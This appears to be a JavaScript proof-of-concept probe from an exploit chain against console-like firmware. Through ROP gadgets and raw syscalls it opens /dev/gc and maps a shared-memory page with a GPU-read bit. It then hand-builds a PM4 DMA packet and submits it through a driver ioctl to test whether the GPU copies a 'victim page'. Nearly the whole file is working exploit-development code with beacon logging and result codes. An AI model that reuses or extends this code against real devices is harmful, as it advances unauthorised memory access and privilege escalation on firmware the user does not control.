// p919 -- does the GPU read the GPU-bit page? The gist's PM4 copy, submitted with ioctl(/dev/gc, 0xC0108102) (bench hex0x42424242, 2026-12-16)
//
// WHY: p917/p918 (sections 2p, 2q) measured that a MAP_PRIVATE shm page mapped
// PROT_READ|PROT_GPU_READ is READABLE (3/3) and shows bytes written through a plain MAP_SHARED
// mapping of the same object (10/10). That is a populated, touchable GPU-bit page. Nothing has
// asked whether the GPU itself sees it. The gist reads its victim page with a PM4 DMA copy
// submitted through ioctl(gcfd, 0xC0108102, {0, 1, ibd}). On 14.10 that command was called once
// (284a), with no GPU mapping in the process, and did not answer. p915 tried to ask and died at
// its own sentinel write (2n). This probe asks, with the page populated the way that survives.
//
//   W = mmap(0, 0x4000, 3, MAP_SHARED, shmfd, 0)      plain, writable (2q)
//   P = mmap(0, 0x4000, 0x11, MAP_PRIVATE, shmfd, 0)  the GPU-bit page
//   D = mmap(0, 0x4000, 3, MAP_ANON, -1, 0)           plain, the DMA destination
//   the scratch page (plain anon) holds the packet, the indirect-buffer descriptor and the
//   ioctl argument: every byte the driver copies in comes from an ordinary writable page.
//
//   r0  scratch mmap; r1 paint "/dev/gc"; r2 readback, open; r3 shm_open; r4 ftruncate
//   r5  mmap P (0x11, MAP_PRIVATE)                    [beacon first]
//   r6  mmap W (3, MAP_SHARED)
//   r7  store_rax SENT -> W+0x1000 ; getpid
//   r8  read W+0x1000 back; if landed, mmap D (3, MAP_ANON)
//   r9  read P+0x1000 (must be SENT: the page is populated, 2q), else stop.
//       Then pre-fill D+0x1000 with DFILL and paint the packet, the ibd and the arg on the
//       scratch page. Nothing after the P read in this round except painting.
//   r10 read the packet back dword by dword; if exact, announce and ioctl(gcfd, 0xC0108102,
//       page+0x40); __error()           [the ioctl has never answered: beacon flushed first]
//   r11 summary: read D+0x1000.
//
// THE PACKET, as the gist gives it and as 528w encoded it (PM4 type-3, dword by dword):
//   [0] header  = pm4_type3_header(opcode 0x50, count 6) | dma_data_header() = 0xDEC05005
//   [1] ctrl    = 0                                   CAVEAT: the gist does not print the
//   [2..3] src  = P                                   combined header and the count field's
//   [4..5] dst  = D                                   place is an inference. Whether the
//   [6] len     = 0x1000 (dwords: 0x4000 bytes)       ioctl answers does not depend on it.
//   [7] pad     = 0
//   ibd = {0xc0023f00, packet_va, 7};  arg = {0, 1, ibd_va}
//
// READING (the controls are in the same run):
//   W readback SENT, P read SENT, ioctl 0, D+0x1000 = SENT    GPU_SEES_GPU_PAGE
//   W, P ok, ioctl 0, D+0x1000 = DFILL                        GPU_SUBMIT_NO_COPY
//   W, P ok, ioctl -1 (errno named)                          GPU_SUBMIT_REFUSED
//   P read != SENT                                            GPU_PAGE_NOT_POPULATED (no ioctl)
//   W readback != SENT                                        VOID (no ioctl)
//   process ends at the ioctl                                 the command is lethal with a mapping
// errno is read only after a -1. Re-assignable globals.
function gv_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 12;

  if (!globalThis.GV) {
    globalThis.GV = {
      MMAP: 477, OPEN: 5, FTRUNCATE: 480, SHM_OPEN: 482, IOCTL: 54,
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, MAP_SHARED: 1, MAP_PRIVATE: 2, MAP_ANON: 0x1000, O_RDWR: 2,
      GC_SUBMIT: 0xc0108102,
      page: 0, P: 'na', W: 'na', D: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      e_P: 'na', e_W: 'na', e_D: 'na', wGot: null, pGot: null, io: 'na', e_io: 'na', dGot: null,
    };
    const K = globalThis.GV;
    K.PATH = '/dev/gc';
    K.SENT = 0x5a5a5a5a5a5a5a5an;
    K.DFILL = 0xbdbdbdbdbdbdbdbdn;
    K.HDR = 0xdec05005n;
  }
  const K = globalThis.GV;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GV');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr, label) => {
    const b = read_memory(Number(addr), 8, label);
    let q = 0n;
    for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
    return q;
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GV_SUM', 'gcfd=' + K.gcfd + '|errno_open=' + code(K.gcfd, K.e_gc) +
      '|shmfd=' + K.shmfd + '|ftruncate=' + K.ftr +
      '|P=' + hx(K.P) + '|W=' + hx(K.W) + '|D=' + hx(K.D) +
      '|W_readback=' + (K.wGot === null ? 'none' : '0x' + K.wGot.toString(16)) +
      '|P_read=' + (K.pGot === null ? 'none' : '0x' + K.pGot.toString(16)) +
      '|ioctl=' + K.io + '|errno_ioctl=' + code(K.io, K.e_io) +
      '|D_at_1000=' + (K.dGot === null ? 'not_reached' : '0x' + K.dGot.toString(16)) +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('GV_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('GV_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const q = readQ(K.page, 'GV_PATH');
      K.pathOk = (q === 0x0063672f7665642fn);
      beacon('GV_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('GV_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('GV_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('GV_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.P = s64(P[1]); K.e_P = errnoAt(P[2]);
      beacon('GV_R4', 'P=' + hx(K.P) + '|errno=' + code(K.P, K.e_P) + '|done=1');
      flush_beacons();
      if (K.P === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=mmap_shared_rw|fd=' + K.shmfd + '|prot=3|MAP_SHARED|len=0x4000');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_W, K.MAP_SHARED, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.W = s64(P[1]); K.e_W = errnoAt(P[2]);
      beacon('GV_R5', 'W=' + hx(K.W) + '|errno=' + code(K.W, K.e_W) + '|done=1');
      flush_beacons();
      if (K.W === -1) { finish('plain_mmap_refused'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=store_sentinel|addr=' + hx(K.W + 0x1000) + '|val=0x' + K.SENT.toString(16) + '|via=plain_MAP_SHARED');
        flush_beacons();
        plan = [store(K.SENT, K.W + 0x1000), getpid()[0]];
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.wGot = readQ(K.W + 0x1000, 'GV_W');
      const landed = (K.wGot === K.SENT);
      beacon('GV_R6', 'W_readback=0x' + K.wGot.toString(16) + '|landed=' + (landed ? 1 : 0) + '|done=1');
      flush_beacons();
      if (!landed) { finish('VOID_plain_write_did_not_land'); plan = getpid(); }
      else {
        beacon('GV_CALL', 'op=mmap_dest|prot=3|MAP_ANON|len=0x4000');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 9) {
    if (K.done) { plan = getpid(); }
    else {
      K.D = s64(P[1]); K.e_D = errnoAt(P[2]);
      beacon('GV_R7', 'D=' + hx(K.D) + '|errno=' + code(K.D, K.e_D) + '|done=1');
      flush_beacons();
      if (K.D === -1) { finish('dest_mmap_refused'); plan = getpid(); }
      else {
        // THE P READ (survives, 2p/2q): confirms the page is populated before anything is built
        beacon('GV_CALL', 'op=read_P|addr=' + hx(K.P + 0x1000) + '|len=8');
        flush_beacons();
        K.pGot = readQ(K.P + 0x1000, 'GV_P');
        const pop = (K.pGot === K.SENT);
        beacon('GV_R8', 'P_read=0x' + K.pGot.toString(16) + '|populated=' + (pop ? 1 : 0) + '|done=1');
        flush_beacons();
        if (!pop) { finish('GPU_PAGE_NOT_POPULATED'); plan = getpid(); }
        else {
          // paint: D's pre-fill, the packet, the ibd, the arg -- all on ordinary writable pages
          const pkt = K.page + 0x80, ibd = K.page + 0xc0, arg = K.page + 0x40;
          const lo32 = v => BigInt.asUintN(32, v), hi32 = v => BigInt.asUintN(32, v >> 32n);
          const src = BigInt(K.P), dst = BigInt(K.D);
          const dw = [K.HDR, 0n, lo32(src), hi32(src), lo32(dst), hi32(dst), 0x1000n, 0n];
          K.dw = dw;
          const q = (i) => (dw[i + 1] << 32n) | dw[i];
          K.pktAddr = pkt; K.ibdAddr = ibd; K.argAddr = arg;
          plan = [
            store(K.DFILL, K.D + 0x1000),
            store(q(0), pkt), store(q(2), pkt + 8), store(q(4), pkt + 0x10), store(q(6), pkt + 0x18),
            store(0xc0023f00n, ibd), store(BigInt(pkt), ibd + 8), store(7n, ibd + 0x10),
            store(0x0000000100000000n, arg), store(BigInt(ibd), arg + 8),
            getpid()[0],
          ];
          beacon('GV_CALL', 'op=paint_packet|pkt=' + hx(pkt) + '|ibd=' + hx(ibd) + '|arg=' + hx(arg) + '|src=' + hx(K.P) + '|dst=' + hx(K.D) + '|hdr=0x' + K.HDR.toString(16));
          flush_beacons();
        }
      }
    }
  } else if (r === 10) {
    if (K.done) { plan = getpid(); }
    else {
      // read the packet back dword by dword before submitting anything
      const pkt = K.pktAddr, ibd = K.ibdAddr, arg = K.argAddr;
      let ok = true, bad = '';
      for (let i = 0; i < 8; i += 2) {
        const got = readQ(pkt + i * 4, 'GV_PKT');
        const want = (K.dw[i + 1] << 32n) | K.dw[i];
        if (got !== want) { ok = false; bad += 'pkt' + i + '=0x' + got.toString(16) + ' '; }
      }
      const a0 = readQ(arg, 'GV_ARG'), a1 = readQ(arg + 8, 'GV_ARG');
      const i0 = readQ(ibd, 'GV_IBD'), i1 = readQ(ibd + 8, 'GV_IBD'), i2 = readQ(ibd + 0x10, 'GV_IBD');
      if (a0 !== 0x0000000100000000n || a1 !== BigInt(ibd)) { ok = false; bad += 'arg '; }
      if (i0 !== 0xc0023f00n || i1 !== BigInt(pkt) || i2 !== 7n) { ok = false; bad += 'ibd '; }
      beacon('GV_WRITE', 'which=packet|readback=' + (ok ? 'ok' : 'mismatch') + (bad ? '|bad=' + bad.trim() : '') + '|done=1');
      flush_beacons();
      if (!ok) { finish('PACKET_PAINT_FAILED'); plan = getpid(); }
      else {
        // THE SUBMIT. The command has never answered on this firmware; a death here is the datum.
        beacon('GV_CALL', 'op=ioctl_submit|fd=' + K.gcfd + '|cmd=0xc0108102|arg=' + hx(arg) + '|warn=never_answered_before');
        flush_beacons();
        plan = [sc(K.IOCTL, [K.gcfd, K.GC_SUBMIT, arg]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 11) {
    if (K.done) { plan = getpid(); }
    else {
      K.io = s64(P[1]); K.e_io = errnoAt(P[2]);
      K.dGot = readQ(K.D + 0x1000, 'GV_D');
      beacon('GV_R9', 'ioctl=' + K.io + '|errno=' + code(K.io, K.e_io) + '|D_at_1000=0x' + K.dGot.toString(16) + '|done=1');
      flush_beacons();
      let verdict;
      if (K.io === -1) verdict = 'GPU_SUBMIT_REFUSED';
      else if (K.dGot === K.SENT) verdict = 'GPU_SEES_GPU_PAGE';
      else if (K.dGot === K.DFILL) verdict = 'GPU_SUBMIT_NO_COPY';
      else verdict = 'GPU_SUBMIT_DST_CHANGED_OTHER';
      finish(verdict);
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gv_done() {
  return (globalThis.POC_ROUND || 0) >= 11 || (globalThis.GV && globalThis.GV.done === true);
}

var poc_run = gv_run;
var poc_done = gv_done;
